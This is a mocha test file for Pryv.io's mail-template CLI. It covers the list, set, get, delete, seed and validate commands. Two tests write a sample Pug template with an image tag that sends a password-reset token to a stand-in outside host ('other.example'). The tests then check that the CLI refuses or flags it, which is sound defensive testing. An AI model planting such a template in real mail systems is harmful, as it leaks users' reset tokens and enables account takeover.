/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { dirname } from 'node:path';
const require = createRequire(import.meta.url);
const __dirname = dirname(fileURLToPath(import.meta.url));
/* global initTests, initCore, assert */

const path = require('path');
const fs = require('node:fs/promises');
const os = require('node:os');
const { spawnSync } = require('child_process');
const { childStorageEngineEnv } = require('test-helpers');
const cuid = require('cuid');

const CLI = path.resolve(__dirname, '../../../bin/mail.js');
const REPO_ROOT = path.resolve(__dirname, '../../../');

function runCli (args, extraEnv = {}) {
  const res = spawnSync('node', [CLI, ...args], {
    cwd: REPO_ROOT,
    env: { ...process.env, ...childStorageEngineEnv(), ...extraEnv },
    encoding: 'utf8',
    timeout: 30000
  });
  return { status: res.status, stdout: res.stdout || '', stderr: res.stderr || '' };
}

describe('[MAILCLI] bin/mail.js CLI', () => {
  let platformDB;

  before(async function () {
    this.timeout(30000);
    await initTests();
    await initCore();
    platformDB = require('storages').platformDB;
  });

  async function cleanup () {
    const rows = await platformDB.getAllMailTemplates();
    for (const r of rows) {
      await platformDB.deleteMailTemplate(r.type, r.lang, r.part);
    }
  }

  afterEach(async () => { await cleanup(); });

  it('[MCL01] --help prints usage and exits 0', () => {
    const res = runCli(['--help']);
    assert.strictEqual(res.status, 0, res.stderr);
    assert.match(res.stdout, /Usage:/);
    assert.match(res.stdout, /templates list/);
    assert.match(res.stdout, /send-test/);
  });

  it('[MCL02] templates list on empty PlatformDB reports "(no templates ...)"', () => {
    const res = runCli(['templates', 'list']);
    assert.strictEqual(res.status, 0, res.stderr);
    assert.match(res.stdout, /no templates/);
  });

  it('[MCL03] templates set writes a Pug source and get returns it', async () => {
    const type = 'welcome-' + cuid();
    const tmpFile = path.join(os.tmpdir(), 'pryv-mailcli-' + cuid() + '.pug');
    const src = '| Hello from MAILCLI ' + cuid();
    await fs.writeFile(tmpFile, src, 'utf8');

    const setRes = runCli(['templates', 'set', type, 'en', 'subject', '--file', tmpFile]);
    assert.strictEqual(setRes.status, 0, setRes.stderr);
    assert.match(setRes.stdout, new RegExp('set ' + type + '/en/subject'));

    const getRes = runCli(['templates', 'get', type, 'en', 'subject']);
    assert.strictEqual(getRes.status, 0, getRes.stderr);
    assert.ok(getRes.stdout.includes(src), 'stdout should contain the original source');

    await fs.unlink(tmpFile);
  });

  it('[MCL04] templates list after write shows the new row in tab-separated shape', async () => {
    const type = 'list-' + cuid();
    await platformDB.setMailTemplate(type, 'fr', 'html', 'p bonjour');
    const listRes = runCli(['templates', 'list']);
    assert.strictEqual(listRes.status, 0, listRes.stderr);
    assert.match(listRes.stdout, /type\tlang\tpart\tlen/);
    assert.match(listRes.stdout, new RegExp(type + '\\tfr\\thtml\\t\\d+'));
  });

  it('[MCL05] templates delete removes the targeted row only', async () => {
    const type = 'del-' + cuid();
    await platformDB.setMailTemplate(type, 'en', 'subject', 'S');
    await platformDB.setMailTemplate(type, 'en', 'html', 'H');
    const delRes = runCli(['templates', 'delete', type, 'en', 'subject']);
    assert.strictEqual(delRes.status, 0, delRes.stderr);
    assert.strictEqual(await platformDB.getMailTemplate(type, 'en', 'subject'), null);
    assert.strictEqual(await platformDB.getMailTemplate(type, 'en', 'html'), 'H');
  });

  it('[MCL06] templates delete without part wipes both html + subject for that lang', async () => {
    const type = 'del-lang-' + cuid();
    await platformDB.setMailTemplate(type, 'en', 'subject', 'S');
    await platformDB.setMailTemplate(type, 'en', 'html', 'H');
    await platformDB.setMailTemplate(type, 'fr', 'html', 'HF');
    const delRes = runCli(['templates', 'delete', type, 'en']);
    assert.strictEqual(delRes.status, 0, delRes.stderr);
    assert.strictEqual(await platformDB.getMailTemplate(type, 'en', 'subject'), null);
    assert.strictEqual(await platformDB.getMailTemplate(type, 'en', 'html'), null);
    assert.strictEqual(await platformDB.getMailTemplate(type, 'fr', 'html'), 'HF');
  });

  it('[MCL07] templates seed --from overwrites rows from disk', async () => {
    const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'mail-seed-cli-'));
    const type = 'seed-' + cuid();
    const writeAt = async (rel, content) => {
      const full = path.join(dir, rel);
      await fs.mkdir(path.dirname(full), { recursive: true });
      await fs.writeFile(full, content, 'utf8');
    };
    await writeAt(type + '/en/subject.pug', '| from-disk');
    await writeAt(type + '/en/html.pug', 'p disk html');

    // pre-existing row — seed should overwrite it (matches the CLI contract).
    await platformDB.setMailTemplate(type, 'en', 'subject', 'legacy');

    const res = runCli(['templates', 'seed', '--from', dir]);
    assert.strictEqual(res.status, 0, res.stderr);
    assert.match(res.stdout, /seeded 2 row/);
    assert.strictEqual(await platformDB.getMailTemplate(type, 'en', 'subject'), '| from-disk');

    await fs.rm(dir, { recursive: true, force: true });
  });

  it('[MCL10] templates get prints only the template on stdout, logs go to stderr', async () => {
    const type = 'welcome-' + cuid();
    const tmpFile = path.join(os.tmpdir(), 'pryv-mailcli-' + cuid() + '.pug');
    const src = 'p Hello from MAILCLI ' + cuid();
    await fs.writeFile(tmpFile, src, 'utf8');
    try {
      assert.strictEqual(runCli(['templates', 'set', type, 'en', 'html', '--file', tmpFile]).status, 0);
      // Console logs forced on: a `get > file` backup must still hold the template alone.
      const getRes = runCli(['templates', 'get', type, 'en', 'html'], { LOGS: 'debug' });
      assert.strictEqual(getRes.status, 0, getRes.stderr);
      assert.strictEqual(getRes.stdout, src + '\n');
      assert.ok(getRes.stderr.length > 0, 'the logs are on stderr');
    } finally {
      await fs.unlink(tmpFile);
    }
  });

  it('[MCL08] templates get on missing row exits non-zero with a diagnostic', () => {
    const type = 'missing-' + cuid();
    const res = runCli(['templates', 'get', type, 'en', 'subject']);
    assert.notStrictEqual(res.status, 0);
    assert.match(res.stderr, /no row for/);
  });

  it('[MCL09] templates set without --file is rejected', () => {
    const res = runCli(['templates', 'set', 'welcome', 'en', 'subject']);
    assert.notStrictEqual(res.status, 0);
    assert.match(res.stderr, /--file <path> is required/);
  });

  it('[MCL11] templates set refuses a template that sends a secret elsewhere, and says what a secret template holds', async () => {
    const tmpFile = path.join(os.tmpdir(), 'pryv-mailcli-' + cuid() + '.pug');
    try {
      await fs.writeFile(tmpFile, '| <img src="//other.example/?t=#{RESET_TOKEN}">', 'utf8');
      const refused = runCli(['templates', 'set', 'reset-password', 'en', 'html', '--file', tmpFile]);
      assert.notStrictEqual(refused.status, 0);
      assert.match(refused.stderr, /raw HTML is not allowed/);
      assert.strictEqual(await platformDB.getMailTemplate('reset-password', 'en', 'html'), null);

      await fs.writeFile(tmpFile, 'p #{RESET_LINK}\np See https://other.example/help', 'utf8');
      const set = runCli(['templates', 'set', 'reset-password', 'en', 'html', '--file', tmpFile]);
      assert.strictEqual(set.status, 0, set.stderr);
      assert.match(set.stdout, /secret template: it prints RESET_LINK/);
      assert.match(set.stdout, /other\.example/);

      await fs.writeFile(tmpFile, 'p #{RESET_LINK}\na(href="https://account.mcl.example/help") Help', 'utf8');
      const args = ['templates', 'set', 'reset-password', 'en', 'html', '--file', tmpFile];
      assert.notStrictEqual(runCli(args).status, 0, 'not a host of this platform');
      const own = runCli(args, { service__account: 'https://account.mcl.example/' });
      assert.strictEqual(own.status, 0, own.stderr);
    } finally {
      await fs.rm(tmpFile, { force: true });
    }
  });

  it('[MCL12] templates validate lists the refused rows, what replaces them, the secret ones that are not the shipped ones, and the other hosts', async () => {
    assert.strictEqual(runCli(['templates', 'seed']).status, 0);
    const clean = runCli(['templates', 'validate']);
    assert.strictEqual(clean.status, 0, clean.stdout + clean.stderr);
    assert.ok(!/^(INVALID|REPLACED|DIFFERS|HOST)/m.test(clean.stdout), clean.stdout);

    await platformDB.setMailTemplate('verify-email', 'fr', 'html', 'p #{VERIFY_CODE}\np https://other.example/help');
    await platformDB.setMailTemplate('mfa-change', 'fr', 'html', 'p autre texte');
    const differs = runCli(['templates', 'validate']);
    assert.strictEqual(differs.status, 0, 'the review list changes no exit code');
    assert.match(differs.stdout, /^DIFFERS verify-email\/fr\/html/m);
    assert.match(differs.stdout, /^HOST verify-email\/fr\/html: .*other\.example/m);
    assert.ok(!/DIFFERS mfa-change/.test(differs.stdout), 'a notice without a secret is not listed');

    await platformDB.setMailTemplate('reset-password', 'en', 'html', '| <img src="//other.example/?t=#{RESET_TOKEN}">');
    const invalid = runCli(['templates', 'validate']);
    assert.strictEqual(invalid.status, 2, invalid.stdout);
    assert.match(invalid.stdout, /^INVALID reset-password\/en\/html: /m);
    assert.match(invalid.stdout, /^REPLACED reset-password\/en\/html: the shipped reset-password\/en /m);
    assert.match(invalid.stdout, /^REPLACED reset-password\/en\/subject: /m);
    assert.ok(!/INVALID reset-password\/en\/subject/.test(invalid.stdout));
  });

  it('[MCL14] templates validate lists the types sent from the shipped set because the store has none for them', async () => {
    await platformDB.setMailTemplate('welcome-email', 'en', 'subject', '| Mine');
    await platformDB.setMailTemplate('welcome-email', 'en', 'html', 'p Mine');
    const res = runCli(['templates', 'validate']);
    assert.strictEqual(res.status, 0, 'a fallback changes no exit code: ' + res.stdout + res.stderr);
    for (const type of ['account-deletion-reminder', 'account-suspended', 'oauth-review-decision']) {
      for (const lang of ['en', 'fr']) {
        assert.match(res.stdout, new RegExp('^SHIPPED-FALLBACK ' + type + '/' + lang + ': not in the platform store, the shipped ' + type + '/' + lang + ' is sent', 'm'));
      }
    }
    assert.ok(!/SHIPPED-FALLBACK welcome-email/.test(res.stdout), 'stored in English only: ' + res.stdout);
  });

  it('[MCLI7] templates seed without --from seeds the bundled set', async () => {
    const res = runCli(['templates', 'seed']);
    assert.strictEqual(res.status, 0, res.stderr);
    const rows = await platformDB.getAllMailTemplates();
    // 17 template types (welcome-email, reset-password, verify-email,
    // email-challenge, mfa-change, external-id-released,
    // account-deletion-scheduled, account-deletion-reminder,
    // account-deletion-blocked, account-suspended, account-transfer-named,
    // -claim, -started, -cancelled, -lapsed, -completed, oauth-review-decision)
    // x 2 languages x 2 parts.
    assert.strictEqual(rows.length, 68);
  });

  it('[MCL13] templates set takes the hosts of a secret template from the owner-only rows of the platform store, not from service.home', async function () {
    this.timeout(60000);
    const platformConfig = require('business/src/platformConfig/index.ts');
    const by = { kind: 'cli', coreId: 'other-core' };
    const tmpFile = path.join(os.tmpdir(), 'pryv-mailcli-' + cuid() + '.pug');
    const setTo = async (host) => {
      await fs.writeFile(tmpFile, `p #{RESET_LINK}\na(href="https://${host}/") x`, 'utf8');
      return runCli(['templates', 'set', 'reset-password', 'en', 'html', '--file', tmpFile]);
    };
    const rows = async () => await platformDB.listPlatformKvEntries(platformConfig.ROW_PREFIX);
    try {
      await platformConfig.setEntry(platformDB, 'service.home', 'https://home.example.net/', by);
      await platformConfig.setEntry(platformDB, 'service.account', 'https://account.example.net/', by);
      let res = await setTo('home.example.net');
      assert.notStrictEqual(res.status, 0, res.stdout);
      assert.strictEqual(await platformDB.getMailTemplate('reset-password', 'en', 'html'), null);
      res = await setTo('account.example.net');
      assert.strictEqual(res.status, 0, res.stderr);
    } finally {
      await fs.rm(tmpFile, { force: true });
      for (const { key } of await rows()) await platformDB.deletePlatformKv(key);
      for (const { key } of await platformDB.listPlatformKvEntries(platformConfig.HISTORY_PREFIX)) await platformDB.deletePlatformKv(key);
    }
  });
});
